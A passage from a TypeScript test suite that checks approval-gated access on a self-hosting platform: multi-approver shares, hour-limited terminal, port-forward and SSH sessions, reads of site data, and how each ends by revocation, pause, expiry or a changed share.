    f.grant("garden", "kim", { id: "kim", ops: ["actions.*"] });
    f.changed();
    const sent = await set(f, { other: { ...backup, approval: request, grantedBy: "bot" } }, "kim");
    expect(sent.ok, JSON.stringify(sent)).toBe(false);
    await night(f);
    expect(start).not.toHaveBeenCalled();
  });

  scenario("an ordinary owner sets it up as before, and it goes on after a Pause", async (f) => {
    const start = ready(f);
    expect(await set(f, { backup }, "owner")).toMatchObject({ ok: true });
    expect((await row(f)).approval).toBeNull();
    await f.op("owner", "pause.set", { paused: true });
    await f.op("owner", "pause.set", { paused: false });
    await night(f);
    expect(start).toHaveBeenCalledTimes(1);
  });

  scenario("asks nobody who could not give the machine", async (f) => {
    ready(f);
    f.unshare();
    f.share(TWO, { targetKind: "card", targetId: "nas" });
    f.changed();
    const refused = await set(f);
    expect(refused.askId).toBeUndefined();
    expect(refused.error!.message).toContain("exec.run on the machine box");
  });
});

scenario("stops a Job that is over without a word, as before, for an ordinary share", async (f) => {
  f.unshare();
  putMeta(f.sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state: "off" }));
  f.flags.enabled = false;
  putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
  putJob(f.sql, {
    id: "done",
    placeId: "box",
    cardId: "box",
    kind: "exec.run",
    caller: "kim",
    state: "succeeded",
    progress: {},
    summary: "done",
    createdAt: Date.now(),
    endedAt: Date.now(),
  });
  const stop = () => f.op("owner", "jobs.stop", { cardId: "box", jobId: "done" });
  expect(await stop()).toMatchObject({ ok: true });
  putMeta(f.sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state: "on" }));
  f.flags.enabled = true;
  f.changed();
  expect(await stop()).toMatchObject({ ok: true });
  expect(await f.own("owner", "jobs.stop", { cardId: "box", jobId: "done" })).toMatchObject({ ok: true });
});

describe("a look into the data of a Site", () => {
  let cardId = "";
  const DATA = [
    "site.rows_list",
    "site.kv_get",
    "site.uploads_stats",
    "site.visitors",
    "site.deliveries",
    "site.time",
  ];
  /** A Site with an entry of the owner under each kind of read rule. */
  const withData = async (f: Fixture) => {
    cardId = crypto.randomUUID();
    putCard(f.sql, card(cardId, { roomId: "garden", capabilities: { workload: { driver: "site" } } }));
    const collections = {
      secret: { rules: { read: "control" } },
      own: { rules: { read: "author | control" } },
      mine: { rules: { read: "author" } },
      open: { rules: { read: "view" } },
    };
    const active = { kv: true, state: true, collections };
    expect(await f.op("owner", "site.configure", { cardId, active })).toMatchObject({ ok: true });
    for (const collection of Object.keys(collections)) {
      const row = { cardId, collection, action: "create", id: collection, data: { text: "of the owner" } };
      expect(await f.op("owner", "site.rows_mutate", row)).toMatchObject({ ok: true });
    }
  };
  const rows = (f: Fixture, collection: string, who = "bot") =>
    f.op(who, "site.rows_list", { cardId, collection });
  const look = (f: Fixture, ops = DATA, who = "bot") =>
    f.op(who, "card.look", { cardId, ops, level: "control" });
  const count = async (f: Fixture, collection: string, who = "bot") => {
    const read = await rows(f, collection, who);
    return read.ok ? read.data.rows.length : read;
  };

  scenario("split approvers on rows and shared state", async (f) => {
    await withData(f);
    f.grant("garden", "kim");
    f.share(TWO, { level: "view", ops: ["site.rows_list"] });
    f.shareAll([
      {
        id: "state",
        targetId: cardId,
        targetKind: "card",
        level: "view",
        ops: ["site.kv_get"],
        requirements: [approval("owner"), approval("kim")],
      },
    ]);
    f.changed();
    const asked = await rows(f, "open");
    expect(asked).toMatchObject(asks);
    const page = (await f.view("kim", asked.askId!))!;
    expect(JSON.stringify(page.decision)).toContain("that view shows");
    await both(f, asked.askId);
    expect(await rows(f, "open")).toMatchObject({ askId: asked.askId });
    await f.approve("kim", asked.askId);
    expect(await count(f, "open")).toBe(1);
    expect(await count(f, "own")).toBe(0);
    expect(await f.op("bot", "site.kv_get", { cardId, key: "state" })).toMatchObject({ ok: true });
    expect((await f.op("bot", "site.visitors", { cardId })).ok).toBe(false);
  });

  for (const level of ["view", "use", "control"] as const)
    for (const limited of [false, true])
      scenario(`parity ${level} limited=${limited}`, async (f) => {
        await withData(f);
        const collections = {
          secret: { rules: { read: "control" } },
          own: { rules: { read: "author | control" } },
          mine: { rules: { read: "author" } },
          open: { rules: { read: "view" } },
          middle: { rules: { read: "use" } },
          closed: { rules: { read: "none" } },
        };
        const active = { kv: true, state: true, collections };
        expect(await f.op("owner", "site.configure", { cardId, active })).toMatchObject({ ok: true });
        f.unshare();
        f.grant("garden", "bot", { id: "writer" });
        f.changed();
        for (const collection of Object.keys(collections)) {
          const row = { cardId, collection, action: "create", id: "bot", data: { text: "by bot" } };
          expect(await f.op("bot", "site.rows_mutate", row)).toMatchObject({ ok: true });
        }
        const settings = { level, ops: limited ? ["site.rows_list"] : null };
        f.grant("garden", "bot", { id: "writer", ...settings });
        f.changed();
        const see = async () => {
          const result: Record<string, unknown> = {};
          for (const collection of Object.keys(collections)) {
            const read = await rows(f, collection);
            result[collection] = read.ok ? read.data : read.error?.code;
          }
          return result;
        };
        const plain = await see();
        f.grant("garden", "kim", { id: "writer" });
        f.share(TWO, settings);
        f.changed();
        const asked = await rows(f, "open");
        expect(asked).toMatchObject(asks);
        await both(f, asked.askId);
        expect(await see()).toEqual(plain);
      });

  for (const end of ["End", "hour", "lower", "pause"])
    scenario(`mixed share after ${end}`, async (f) => {
      await withData(f);
      f.grant("garden", "bot", { id: "plain", level: "view" });
      const asked = await look(f);
      await both(f, asked.askId);
      expect(await look(f)).toMatchObject({ ok: true });
      expect(await count(f, "own")).toBe(1);
      if (end === "End")
        expect(await f.op("bot", "card.look_end", { cardId, request: asked.askId })).toMatchObject({
          ok: true,
        });
      if (end === "hour") f.advance(HOUR);
      if (end === "lower") {
        f.share(TWO, { level: "use" });
        f.changed();
      }
      if (end === "pause") f.pause(true);
      expect(await count(f, "own")).toBe(0);
      expect(await count(f, "open")).toBe(1);
    });

  scenario("opening logs first leaves the data separate on both Sites", async (f) => {
    await withData(f);
    const first = cardId;
    const input = { cardId, ops: ["jobs.list"] };
    const asked = await f.op("bot", "card.look", input);
    await both(f, asked.askId);
    expect(await f.op("bot", "card.look", input)).toMatchObject({ ok: true });
    const data = await rows(f, "open");
    expect(data).toMatchObject(asks);
    await both(f, data.askId);
    expect(await count(f, "open")).toBe(1);
    await withData(f);
    expect(cardId).not.toEqual(first);
    expect(await rows(f, "open")).toMatchObject(asks);
  });

  scenario("opens every entry for an hour, on one request, and says so", async (f) => {
    await withData(f);
    const asked = await rows(f, "secret");
    expect(asked).toMatchObject(asks);
    const seen = (await f.view("jo", asked.askId!))!;
    expect(seen.text).toMatch(/^look into the data of /);
    const says = seen.decision!.lines.map(({ text }) => text).join(" ");
    for (const part of [
      "of everybody",
      "who wrote them",
      "files themselves stay closed",
      "never an email address",
    ])
      expect(says).toContain(part);
    expect(says).not.toMatch(/logs|Jobs/);
    expect(JSON.stringify(seen.decision!.undo)).toContain("of other people");
    await both(f, asked.askId);
    for (const collection of ["secret", "own", "open"]) expect(await count(f, collection)).toBe(1);
    expect(await count(f, "mine")).toBe(0);
    expect(await f.op("bot", "site.kv_get", { cardId, key: "state" })).toMatchObject({ ok: true });
    for (const op of DATA.slice(2)) expect(await f.op("bot", op, { cardId }), op).toMatchObject({ ok: true });
    expect(f.requests()).toEqual(["consumed"]);
    // Only reads, and nothing of the inside: that is another request.
    const row = { cardId, collection: "open", action: "delete", id: "open" };
    expect(await f.op("bot", "site.rows_mutate", row)).toMatchObject(asks);
    expect(await f.op("bot", "site.export", { cardId })).toMatchObject(asks);
    expect(await f.op("bot", "jobs.list", { cardId })).toMatchObject(asks);
    f.advance(HOUR);
    expect(await rows(f, "open")).toMatchObject(asks);
  });

  scenario("ends with End, with the share, and never comes together with the logs", async (f) => {
    await withData(f);
    expect(await look(f, ["site.rows_list", "jobs.list"])).toMatchObject({
      ok: false,
      error: { code: "invalid", message: expect.stringContaining("look of its own") },
    });
    expect(await f.op("bot", "card.look", { cardId: "app", ops: ["site.rows_list"] })).toMatchObject({
      ok: false,
      error: { code: "invalid" },
    });
    expect(f.requests()).toEqual([]);
    for (const end of [
      (request: string) => f.op("bot", "card.look_end", { cardId, request }),
      () => {
        f.unshare();
        f.changed();
        f.share(TWO);
        f.changed();
      },
    ]) {
      const asked = await look(f);
      await both(f, asked.askId);
      expect(await look(f)).toMatchObject({ ok: true });
      expect(await count(f, "secret")).toBe(1);
      await end(asked.askId!);
      expect(await rows(f, "secret")).toMatchObject(asks);
    }
  });

  scenario("leaves an ordinary share as it is, and adds the rest once it is open", async (f) => {
    await withData(f);
    f.grant("garden", "bot", { id: "plain", level: "view" });
    expect(await count(f, "open")).toBe(1);
    expect(await count(f, "own")).toBe(0);
    expect(await rows(f, "secret")).toMatchObject({ ok: false, error: { code: "refused" } });
    expect(f.requests()).toEqual([]);
    const asked = await look(f);
    await both(f, asked.askId);
    expect(await look(f)).toMatchObject({ ok: true });
    for (const collection of ["secret", "own", "open"]) expect(await count(f, collection)).toBe(1);
    expect(await count(f, "mine")).toBe(0);
  });

  for (const level of ["view", "use"] as const)
    scenario(`shows with ${level} and approvals what ${level} shows without them`, async (f) => {
      await withData(f);
      f.share(TWO, { level });
      f.changed();
      const asked = await rows(f, "open");
      expect(asked).toMatchObject(asks);
      const says = (await f.view("jo", asked.askId!))!.decision!.lines.map(({ text }) => text).join(" ");
      expect(says).toContain(`that ${level} shows, and who wrote them`);
      expect(says).not.toMatch(/of everybody|visitors/);
      await both(f, asked.askId);
      const see = async () => {
        const all = [];
        for (const collection of ["secret", "own", "mine", "open"]) {
          const read = await count(f, collection);
          all.push(typeof read === "number" ? read : read.error?.code);
        }
        return all;
      };
      const open = await see();
      expect(open).toEqual(["refused", 0, 0, 1]);
      // An owner alone gives the same share without approvals.
      f.unshare();
      f.changed();
      f.grant("garden", "bot", { level });
      expect(await see()).toEqual(open);
      expect(f.requests()).toEqual(["consumed"]);
    });

  scenario("a workflow run asks for each read by itself, at the level of its share", async (f) => {
    await withData(f);
    f.share(TWO, { who: "shop" });
    f.changed();
    const read = (collection: string) => f.as(CALLERS.repo.as!, "site.rows_list", { cardId, collection });
    const asked = await read("secret");
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    await both(f, asked.askId);
    expect((await read("secret")).data.rows).toHaveLength(1);
    expect(await read("own")).toMatchObject(asks);
  });

  scenario("asks nobody for a wrong input", async (f) => {
    await withData(f);
    expect(await f.op("bot", "site.rows_list", { cardId })).toMatchObject({ error: { code: "invalid" } });
    expect(
      await f.op("bot", "card.look", { cardId: "app", ops: ["jobs.list"], level: "view" }),
    ).toMatchObject({
      error: { code: "invalid" },
    });
    expect(f.requests()).toEqual([]);
  });

  scenario("a share for single operations cannot ask for more than it shows", async (f) => {
    await withData(f);
    f.share(TWO, { ops: ["site.rows_list"] });
    f.changed();
    expect(await look(f, ["site.rows_list"])).toMatchObject({ ok: false, error: { code: "refused" } });
    expect(f.requests()).toEqual([]);
    const asked = await rows(f, "open");
    const says = (await f.view("jo", asked.askId!))!.decision!.lines.map(({ text }) => text).join(" ");
    expect(says).toContain("that view shows");
  });

  scenario("nobody else reads on it", async (f) => {
    await withData(f);
    const asked = await look(f);
    await both(f, asked.askId);
    expect(await look(f)).toMatchObject({ ok: true });
    expect((await rows(f, "secret", "kim")).ok).toBe(false);
  });
});

describe("a terminal and other connections, for an hour", () => {
  const port = { workload: { driver: "port", hostname: "db.example.com", port: 5432, protocol: "tcp" } };
  const machine = (f: Fixture) => {
    machineOf(f);
    const at = { roomId: "garden", placeId: "box" } as const;
    putCard(f.sql, card("db", { ...at, capabilities: port as never }));
    putRoom(f.sql, { id: "attic", name: "Attic", parentRoomId: null });
    putCard(
      f.sql,
      card("diary", { roomId: "attic", placeId: "box", capabilities: { workload: { driver: "compose" } } }),
    );
    putJob(f.sql, {
      id: "import",
      placeId: "box",
      cardId: "tool",
      kind: "exec.run",
      caller: "kim",
      state: "running",
      progress: {},
      summary: "npm run import",
      createdAt: Date.now(),
      endedAt: null,
    });
    f.changed();
  };
  const CALLS: Readonly<Record<string, readonly [input: object, says: readonly string[]]>> = {
    "exec.forward": [{ cardId: "box", port: 5432 }, ["port 5432 of box", "no password"]],
    "ports.connect": [{ cardId: "db" }, ["port 5432 of box"]],
    "jobs.attach": [
      { cardId: "tool", jobId: "import" },
      ["npm run import", "can type into it", "stops getting its output", "can stop it"],
    ],
  };
  const open = async (f: Fixture, op = "exec.forward") => {
    const call = () => f.op("bot", op, { ...CALLS[op]![0], key: f.thumbprint });
    const asked = await call();
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    const page = (await f.view("jo", asked.askId!))!.decision!;
    await both(f, asked.askId);
    const opened = await call();
    expect(opened, JSON.stringify(opened)).toMatchObject({ ok: true, data: { kind: "session" } });
    expect(await f.opens(opened.data)).toMatchObject({ ok: true });
    return { call, id: asked.askId!, page, ...(opened.data as { jobId: string; endsAt: number }) };
  };
  const revoked = (f: Fixture) =>
    currentProjection(f.sql)!.compileOffline(
      (graph) => revokedJobs(f.sql, graph, Date.now(), f.sessionHolds).get("box" as never) ?? [],
    );
  const inside = (f: Fixture) => openLooks(f.sql, Date.now());

  for (const [op, [{ cardId }, says]] of Object.entries(CALLS) as [string, [{ cardId: string }, string[]]][])
    scenario(`${op}: says what it reaches, opens once, and shows until when`, async (f) => {
      machine(f);
      const { call, id, page, endsAt } = await open(f, op);
      const text = page.lines.map((each) => each.text).join(" ");
      for (const part of ["You do not see what happens in it.", ...says]) expect(text).toContain(part);
      expect(page.access).toEqual({ ms: HOUR });
      expect(endsAt).toBeGreaterThan(Date.now() + HOUR - 60_000);
      expect(inside(f)).toMatchObject([{ id, caller: "bot", cardId, terminal: op, until: endsAt }]);
      // As often as they like, until the same end, and nothing to read.
      f.advance(HOUR / 2);
      const again = await call();
      expect(again, JSON.stringify(again)).toMatchObject({ ok: true, data: { endsAt } });
      expect(await f.opens(again.data)).toMatchObject({ ok: true });
      expect(f.requests()).toEqual(["consumed"]);
      expect(await f.op("bot", "jobs.list", { cardId })).toMatchObject(asks);
      expect(f.sessionHolds(id, endsAt - 1)).toBe(true);
      expect(f.sessionHolds(id, endsAt)).toBe(false);
    });

  scenario("kitshn ssh: names the user and what else runs as that user, with one certificate", async (f) => {
    const user = vi.spyOn(ConnectBridge.prototype, "osUser").mockReturnValue("dev");
    machine(f);
    const sshPublicKey =
      "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl me@laptop";
    const call = () => f.op("bot", "exec.ssh", { cardId: "box", sshPublicKey, key: f.thumbprint });
    const asked = await call();
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    const page = (await f.view("jo", asked.askId!))!.decision!;
    const text = page.lines.map((each) => each.text).join(" ");
    for (const part of [
      "everything there that the user dev can",
      "become administrator",
      "its apps: app and 1 that not",
    ])
      expect(text).toContain(part);
    expect(text).not.toContain("diary");
    expect(JSON.stringify(page.undo)).toContain("connects box again");
    await both(f, asked.askId);
    const opened = await call();
    expect(opened, JSON.stringify(opened)).toMatchObject({
      ok: true,
      data: { user: "dev", cert: expect.stringContaining("ssh-ed25519-cert"), endsAt: expect.any(Number) },
    });
    // `kitshn ssh` makes a new key each time, and the approvals are not for one key.
    const other =
      "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAABAgMEBQYHCAkKCwwNDg8QERITFBUWFxgZGhscHR4f other@laptop";
    const again = await f.op("bot", "exec.ssh", { cardId: "box", sshPublicKey: other, key: f.thumbprint });
    expect(again, JSON.stringify(again)).toMatchObject({ ok: true });
    user.mockRestore();
  });

  scenario("another port, another caller and the time after the hour ask again", async (f) => {
    machine(f);
    const { call, jobId } = await open(f);
    f.report(jobId, { kind: "start" });
    f.report(jobId, { kind: "exit", code: 0, signal: null });
    // Closed, and still open to come back.
    expect(inside(f)).toHaveLength(1);
    const forward = (port: number, who = "bot") =>
      f.op(who, "exec.forward", { cardId: "box", port, key: f.thumbprint });
    expect(await forward(5433)).toMatchObject(asks);
    expect((await forward(5432, "kim")).ok).toBe(false);
    f.advance(HOUR + 10);
    await f.settle();
    expect(await call()).toMatchObject(asks);
  });

  scenario("ends with a share that ends before the hour", async (f) => {
    machine(f);
    const until = Date.now() + 8 * 60_000;
    f.share(TWO, { endsAt: until });
    f.changed();
    const { endsAt } = await open(f);
    expect(endsAt).toBe(until);
    expect(lookEndsAt(f.sql, "box" as never, Date.now())).toEqual([until]);
  });

  scenario("one End closes everything that was opened on it", async (f) => {
    machine(f);
    const { call, id, jobId } = await open(f);
    f.report(jobId, { kind: "start" });
    const second = (await call()).data;
    expect(await f.opens(second)).toMatchObject({ ok: true });
    f.report(second.jobId, { kind: "start" });
    expect(await f.op("bot", "card.look_end", { cardId: "box", request: id })).toMatchObject({ ok: true });
    expect(revoked(f)).toEqual(expect.arrayContaining([jobId, second.jobId]));
    expect(await call()).toMatchObject(asks);
  });

  scenario("jobs attach asks nobody for a Job without output", async (f) => {
    machine(f);
    const attach = () => f.op("bot", "jobs.attach", { cardId: "tool", jobId: "import", key: f.thumbprint });
    f.sql.exec("UPDATE jobs SET kind='exec.forward' WHERE id='import'");
    expect(await attach()).toMatchObject({ ok: false, error: { code: "invalid" } });
    expect(f.requests()).toEqual([]);
    f.sql.exec("UPDATE jobs SET kind='action' WHERE id='import'");
    expect(await attach()).toMatchObject(asks);
  });

  scenario("jobs attach names the Job only to who may read it", async (f) => {
    machine(f);
    f.grant("garden", "jo", { id: "jo", ops: ["jobs.attach"] });
    f.changed();
    const asked = await f.op("bot", "jobs.attach", { cardId: "tool", jobId: "import", key: f.thumbprint });
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    const text = JSON.stringify((await f.view("jo", asked.askId!))!.decision);
    expect(text).toContain("The Job: import");
    expect(text).not.toContain("npm run import");
  });

  const ends: Readonly<Record<string, (f: Fixture, id: string) => unknown>> = {
    "with End": (f, request) => f.op("bot", "card.look_end", { cardId: "box", request }),
    "with the share": (f) => (f.unshare(), f.changed()),
    "after the hour": async (f) => (f.advance(HOUR + 10), f.settle()),
  };
  for (const [how, end] of Object.entries(ends))
    scenario(`closes ${how}, for good`, async (f) => {
      machine(f);
      const { id, jobId } = await open(f);
      f.report(jobId, { kind: "start" });
      expect(revoked(f)).not.toContain(jobId);
      const now = Date.now();
      expect(lookEndsAt(f.sql, "box" as never, now)).toHaveLength(1);
      await end(f, id);
      expect(revoked(f)).toContain(jobId);
      expect(inside(f)).toEqual([]);
      f.share(TWO);
      f.changed();
      expect(f.sessionHolds(id, Date.now())).toBe(false);
    });

  scenario("a second login of the same person reuses the hour", async (f) => {
    machine(f);
    f.share(TWO, { who: "kim" });
    const input = { cardId: "box", port: 5432, key: f.thumbprint };
    const call = () => f.own("kim", "exec.forward", input);
    const asked = await call();
    expect(asked).toMatchObject(asks);
    await both(f, asked.askId);
    const first = await call();
    expect(first.ok).toBe(true);
    f.advance(2000);
    f.newLogin("kim");
    expect(await call()).toMatchObject({ ok: true, data: { endsAt: first.data.endsAt } });
  });

  scenario("a replacement caller machine asks again, even when the target is unchanged", async (f) => {
    machine(f);
    f.share(TWO, { who: "studio" });
    const call = (externalId: string) =>
      f.as({ verifier: "token", externalId }, "exec.forward", {
        cardId: "box",
        port: 5432,
        key: f.thumbprint,
      });
    const asked = await call("studio.access");
    expect(asked).toMatchObject(asks);
    await both(f, asked.askId);
    const first = await call("studio.access");
    expect(first.ok).toBe(true);
    machineOf(f, "new.access");
    f.changed();
    expect(await call("new.access")).toMatchObject(asks);
    expect((await f.opens(first.data)).ok).toBe(false);
  });

  scenario("a certificate failure leaves a reusable hour and explains the retry", async (f) => {
    vi.spyOn(ConnectBridge.prototype, "osUser").mockReturnValue("dev");
    machine(f);
    const sshPublicKey =
      "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl me@laptop";
    const call = () => f.op("bot", "exec.ssh", { cardId: "box", sshPublicKey, key: f.thumbprint });
    const asked = await call();
    await both(f, asked.askId);
    f.failNextCertificate();
    const failed = await call();
    expect(failed.ok).toBe(false);
    expect(f.requests()).toEqual(["consumed"]);
    const until = inside(f)[0]!.until;
    expect(await call()).toMatchObject({ ok: true, data: { endsAt: until } });
    expect(failed.error?.message).toMatch(/retry|again/i);
  });

  scenario("an unopened Pass expires without moving the end", async (f) => {
    machine(f);
    const call = () => f.op("bot", "exec.forward", { cardId: "box", port: 5432, key: f.thumbprint });
    const asked = await call();
    await both(f, asked.askId);
    const grant = (await call()).data;
    f.advance(65000);
    expect((await f.opens(grant)).ok).toBe(false);
    const again = (await call()).data;
    expect(again.endsAt).toBe(grant.endsAt);
    expect((await f.opens(again)).ok).toBe(true);
  });

  scenario("jobs.attach and a different Job, a command, logs and a different operation", async (f) => {
    machine(f);
    putJob(f.sql, {
      id: "another",
      placeId: "box",
      cardId: "tool",
      kind: "exec.run",
      caller: "kim",
      state: "running",
      progress: {},
      summary: "npm run second",
      createdAt: Date.now(),
      endedAt: null,
    });
    await open(f, "jobs.attach");
    expect(
      await f.op("bot", "jobs.attach", { cardId: "tool", jobId: "another", key: f.thumbprint }),
    ).toMatchObject(asks);
    expect(await f.op("bot", "jobs.output", { cardId: "tool", jobId: "import" })).toMatchObject(asks);
    expect(await f.op("bot", "exec.run", { cardId: "box", argv: ["pwd"], key: f.thumbprint })).toMatchObject(
      asks,
    );
    expect(await f.op("bot", "ports.connect", { cardId: "db", key: f.thumbprint })).toMatchObject(asks);
  });

  /** What Kim asks with a passkey, and what the same login then does without another question. */
  const VERIFIED: Readonly<
    Record<string, (f: Fixture) => Promise<{ input: object; goOn?: (first: Answer) => [string, object] }>>
  > = {
    "exec.forward": async (f) => ({ input: { cardId: "box", port: 5432, key: f.thumbprint } }),
    "card.look": async () => ({
      input: { cardId: "app", ops: ["jobs.list"] },
      goOn: () => ["jobs.list", { cardId: "app" }],
    }),
    "secrets.read": async (f) => {
      const input = { cardId: "api", key: "TOKEN" };
      await f.op("owner", "secrets.set", { ...input, value: "x", preview: false });
      return { input };
    },
    "site.export": async (f) => {
      const cardId = crypto.randomUUID();
      putCard(f.sql, card(cardId, { roomId: "garden", capabilities: { workload: { driver: "site" } } }));
      const active = { kv: true, uploads: { enabled: true, create: "use", read: "view" } };
      await f.op("owner", "site.configure", { cardId, active });
      const file = { filename: "one.txt", contentType: "text/plain", sizeBytes: 5, createdAt: 1 };
      const sha = await sha256("first");
      await f.op("owner", "site.upload_add", { cardId, id: "one", ...file, sha256: sha }, "first");
      return {
        input: { cardId },
        goOn: ({ data }) => ["site.upload_read", { cardId, id: "one", copy: data.files.one }],
      };
    },
  };
  for (const [op, prepare] of Object.entries(VERIFIED))
    scenario(`${op}: only the login that verified goes on with the approvals`, async (f) => {
      machine(f);
      f.share([...TWO, { kind: "verification", methods: ["access-passkey"], maxAgeMs: 600_000 }], {
        who: "kim",
      });
      const { input, goOn } = await prepare(f);
      const call = (parent?: string) => f.own("kim", op, input, parent ? { parent } : {});
      const asked = await call();
      expect(asked, JSON.stringify(asked)).toMatchObject(asks);
      const id = asked.askId!;
      await both(f, id);
      await kimVerifies(f, id);
      // Cloudflare renews the sign-in in between: a new token, and the same login.
      f.advance(1500);
      const first = await call(id);
      expect(first, JSON.stringify(first)).toMatchObject({ ok: true });
      const [next, what] = goOn?.(first) ?? [op, input];
      expect(await f.own("kim", next, what)).toMatchObject({ ok: true });
      f.advance(2000);
      f.newLogin("kim");
      expect((await f.own("kim", next, what)).ok).toBe(false);
      // Also without any login of kitshn, as an older command line calls.
      expect((await f.op("kim", next, what)).ok).toBe(false);
    });

  scenario("replacing a share with an earlier end invalidates an open hour", async (f) => {
    machine(f);
    const { id, call } = await open(f);
    f.share(TWO, { endsAt: Date.now() + 300_000 });
    expect(f.sessionHolds(id, Date.now())).toBe(false);
    expect(await call()).toMatchObject(asks);
  });

  scenario("an approver whose share expires early limits every reopening", async (f) => {
    machine(f);
    const until = Date.now() + 120_000;
    f.grant("garden", "jo", { id: "jo", endsAt: until });
    f.changed();
    const { call, endsAt } = await open(f);
    expect(endsAt).toBe(until);
    f.advance(60_000);
    expect((await call()).data.endsAt).toBe(until);
  });

  scenario("typed run warns but has no hour", async (f) => {
    machine(f);
    const call = () =>
      f.op("bot", "exec.run", { cardId: "box", argv: ["cat"], key: f.thumbprint, stdin: true });
    const asked = await call();
    const page = (await f.view("jo", asked.askId!))!;
    expect(page.command?.input).toBe("typed");
    expect(JSON.stringify(page.decision?.undo)).toContain("key of box");
    await both(f, asked.askId);
    expect((await call()).data.endsAt).toBeUndefined();
    expect(inside(f)).toEqual([]);
  });

  scenario("feature off refuses a combined Wire but leaves a plain one alone", async (f) => {
    machine(f);
    f.flags.enabled = false;
    f.restart();
    const call = () => f.op("bot", "exec.forward", { cardId: "box", port: 5432, key: f.thumbprint });
    expect((await call()).ok).toBe(false);
    expect(f.requests()).toEqual([]);
    f.grant("garden", "bot", { id: "plain" });
    const direct = await call();
    expect(direct.ok).toBe(true);
    expect(direct.data.endsAt).toBeUndefined();
    expect((await f.opens(direct.data)).ok).toBe(true);
    expect(inside(f)).toEqual([]);
  });

  scenario("SSH without apps names the user and key without a list of apps", async (f) => {
    vi.spyOn(ConnectBridge.prototype, "osUser").mockReturnValue("dev");
    putCard(f.sql, card("empty", { roomId: "garden", capabilities: { place: {} } }));
    const sshPublicKey =
      "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl me@laptop";
    const asked = await f.op("bot", "exec.ssh", { cardId: "empty", sshPublicKey, key: f.thumbprint });
    expect(asked).toMatchObject(asks);
    const page = JSON.stringify((await f.view("jo", asked.askId!))!.decision);
    expect(page).toContain("user dev");
    expect(page).toContain("key of empty");
    expect(page).not.toContain("its apps:");
  });

  const changePort = (f: Fixture) => {
    putCard(
      f.sql,
      card("db", {
        roomId: "garden",
        placeId: "box",
        capabilities: { workload: { ...port.workload, port: 6543 } } as never,
      }),
    );
    f.changed();
  };

  scenario("a changed port on the same card asks again", async (f) => {
    machine(f);
    const { call } = await open(f, "ports.connect");
    changePort(f);
    const result = await call();
    if (result.ok)
      expect(await f.opens(result.data)).toMatchObject({
        ok: true,
        job: { spec: { kind: "connect", ports: [6543] } },
      });
    expect({ ok: result.ok, asked: Boolean(result.askId) }).toEqual({ ok: false, asked: true });
  });

  scenario("a port change between asking and first use needs a new page", async (f) => {
    machine(f);
    const call = () => f.op("bot", "ports.connect", { cardId: "db", key: f.thumbprint });
    const first = await call();
    await both(f, first.askId);
    changePort(f);
    const result = await call();
    expect(result.askId).toBeDefined();
    expect(result.askId).not.toBe(first.askId);
  });

  scenario("a port approver with no machine share sees no private machine name", async (f) => {
    machine(f);
    putCard(f.sql, {
      ...card("box", { roomId: "shed", capabilities: { place: {} } }),
      name: "Private laptop",
    });
    f.changed();
    const asked = await f.op("bot", "ports.connect", { cardId: "db", key: f.thumbprint });
    expect(asked).toMatchObject(asks);
    expect(
      readState(f.sql, loadGraph(f.sql), "jo" as MemberId, Date.now()).cards.some((c) => c.id === "box"),
    ).toBe(false);
    const page = (await f.view("jo", asked.askId!))!.decision!;
    expect(page.lines.map((l) => l.text).join(" ")).not.toContain("Private laptop");
  });

  for (const cut of ["pause", "lockdown", "owner", "jo", "End", "time", "machine", "share"])
    scenario("an active Session, an unused Pass and opening again end with " + cut, async (f) => {
      machine(f);
      if (cut === "time") f.share(TWO, { endsAt: Date.now() + 5000 });
      const { id, call, jobId } = await open(f);
      f.report(jobId, { kind: "start" });
      const pass = (await call()).data;
      if (cut === "End") await f.op("bot", "card.look_end", { cardId: "box", request: id });
      if (cut === "pause" || cut === "lockdown") putMeta(f.sql, PAUSE_MODE_KEY, cut);
      if (cut === "owner") f.dropOwner();
      if (cut === "jo") f.grant("shed", "jo", { id: "jo" });
      if (cut === "share") f.unshare();
      if (cut === "machine")
        putCard(
          f.sql,
          card("box", {
            roomId: "garden",
            capabilities: {
              place: {
                machine: {
                  clientId: "new.access",
                  key: { kind: "public", publicKey: "new", fingerprint: "new" },
                },
              },
            } as never,
          }),
        );
      if (cut === "time") f.advance(6000);
      f.changed();
      expect(revoked(f)).toContain(jobId);
      expect(inside(f)).toEqual([]);
      f.pause(false);
      if (cut === "owner") f.grant(KITSHN_ROOM_ID, "owner", { id: "admin" });
      if (cut === "jo") f.grant("garden", "jo", { id: "jo" });
      if (cut === "machine") machineOf(f);
      if (cut === "share" || cut === "time") f.share(TWO);
      f.changed();
      expect(await f.opens(pass)).toMatchObject({ ok: false });
      expect(await call()).toMatchObject(asks);
    });

  scenario("offline before the first use keeps the approvals", async (f) => {
    machine(f);
    const call = () => f.op("bot", "exec.forward", { cardId: "box", port: 5432, key: f.thumbprint });
    const asked = await call();
    await both(f, asked.askId);
    f.sites.offline = true;
    expect((await call()).ok).toBe(false);
    expect(f.requests()).toEqual([null]);
    f.sites.offline = false;
    expect((await call()).ok).toBe(true);
  });

  scenario("an ordinary share opens one as before, with no end", async (f) => {
    machine(f);
    f.grant("garden", "bot", { id: "plain" });
    const opened = await f.op("bot", "exec.forward", { cardId: "box", port: 5432, key: f.thumbprint });
    expect(opened).toMatchObject({ ok: true, data: { kind: "session" } });
    expect(opened.data.endsAt).toBeUndefined();
    expect(inside(f)).toEqual([]);
  });

  it("names the apps of the machine that everybody sees, and only counts the others", () => {
    const at = (id: string, driver = "compose") => ({
      ...card(id, { roomId: "garden", placeId: "box", capabilities: { workload: { driver } } }),
      name: id,
    });
    const graph = buildGraph({
      rooms: [{ id: "garden", name: "Garden", parentRoomId: null }],
